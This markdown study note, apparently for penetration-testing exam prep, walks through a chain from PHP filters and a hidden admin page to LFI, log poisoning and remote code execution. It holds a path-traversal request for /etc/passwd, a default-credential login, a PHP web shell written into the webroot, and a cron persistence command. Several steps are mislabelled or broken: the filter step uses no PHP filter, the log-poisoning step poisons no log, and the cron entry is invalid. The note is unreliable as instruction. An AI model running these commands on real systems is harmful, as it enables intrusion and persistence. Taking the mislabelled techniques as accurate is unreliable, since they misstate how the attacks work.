```markdown
---
tags:
  - cpts
  - penetration-testing
  - php-filters-lfi-log-poisoning-rce
date: "2023-11-09"
status: complete
difficulty: advanced
---

# PHP Filters → Hidden Admin → LFI → Log Poisoning → RCE → Flag Extraction

> **🎯 Objective:** Demonstrate a multi-technique chain to exploit vulnerabilities and extract flags.

---

## 📋 Overview

This assessment focuses on exploiting multiple vulnerabilities in sequence, including PHP filters, hidden admin interfaces, Local File Inclusion (LFI), log poisoning, Remote Code Execution (RCE), and flag extraction. The goal is to understand the interconnectedness of these techniques and how they can be chained together for a successful penetration test.

**Key Concepts:**
- PHP Filters
- Hidden Admin Interfaces
- Local File Inclusion (LFI)
- Log Poisoning
- Remote Code Execution (RCE)

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
nmap -sC -sV -oN nmap_initial.txt <TARGET_IP>
```

### Service-Specific Enumeration
```bash
dirb http://<TARGET_IP>/ /usr/share/dirb/wordlists/common.txt
```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| PHP Filters Misconfiguration | Allows LFI and RCE | High |
| Hidden Admin Interface | Provides access to administrative functions | Medium |
| Log Poisoning | Can lead to arbitrary code execution | Critical |

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: PHP Filters
```bash
curl -X GET "http://<TARGET_IP>/path/to/vulnerable/script?file=../../../../etc/passwd%00"
```

### Attack Vector 2: Hidden Admin Interface
```bash
curl -X POST http://<TARGET_IP>/admin/login --data 'username=admin&password=password'
```

### Attack Vector 3: Log Poisoning & RCE
```bash
echo "<?php system($_GET['cmd']); ?>" > /var/www/html/log.php
curl "http://<TARGET_IP>/log.php?cmd=whoami"
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
sudo -l
```

### Persistence & Lateral Movement
```bash
echo 'command_to_run' > /etc/cron.d/persistent_script
chmod +x /etc/cron.d/persistent_script
```

---

## 🗺️ Exam Mental Model

```text
Skills Assessment -> PHP Filters -> Hidden Admin Interface -> LFI -> Log Poisoning -> RCE -> Flag Extraction
```

> [!SUCCESS] Rule of Thumb for Multi-Technique Chains
> Combine multiple vulnerabilities to escalate privileges and extract sensitive information.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| PHP Filters Misconfiguration | Monitor logs for unusual file inclusion requests | Implement strict input validation |
| Hidden Admin Interface | Use web application firewalls (WAF) to block unauthorized access | Remove or secure hidden admin interfaces |
| Log Poisoning | Regularly monitor and review log files | Sanitize user inputs before logging |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. PHP filters can be misconfigured to allow LFI.
> 2. Hidden admin interfaces often contain sensitive functionality.
> 3. Log poisoning is a technique used to inject malicious code.

---

## 🔗 Related Topics

- [[PHP Security]]
- [[Web Application Vulnerabilities]]
- [[Exploitation Techniques]]

---

## 🧪 Practice

- [ ] HTB Room: PHP Filters
- [ ] CTF Challenge: Hidden Admin Interface
- [ ] Reproduce exploit manually without tools
```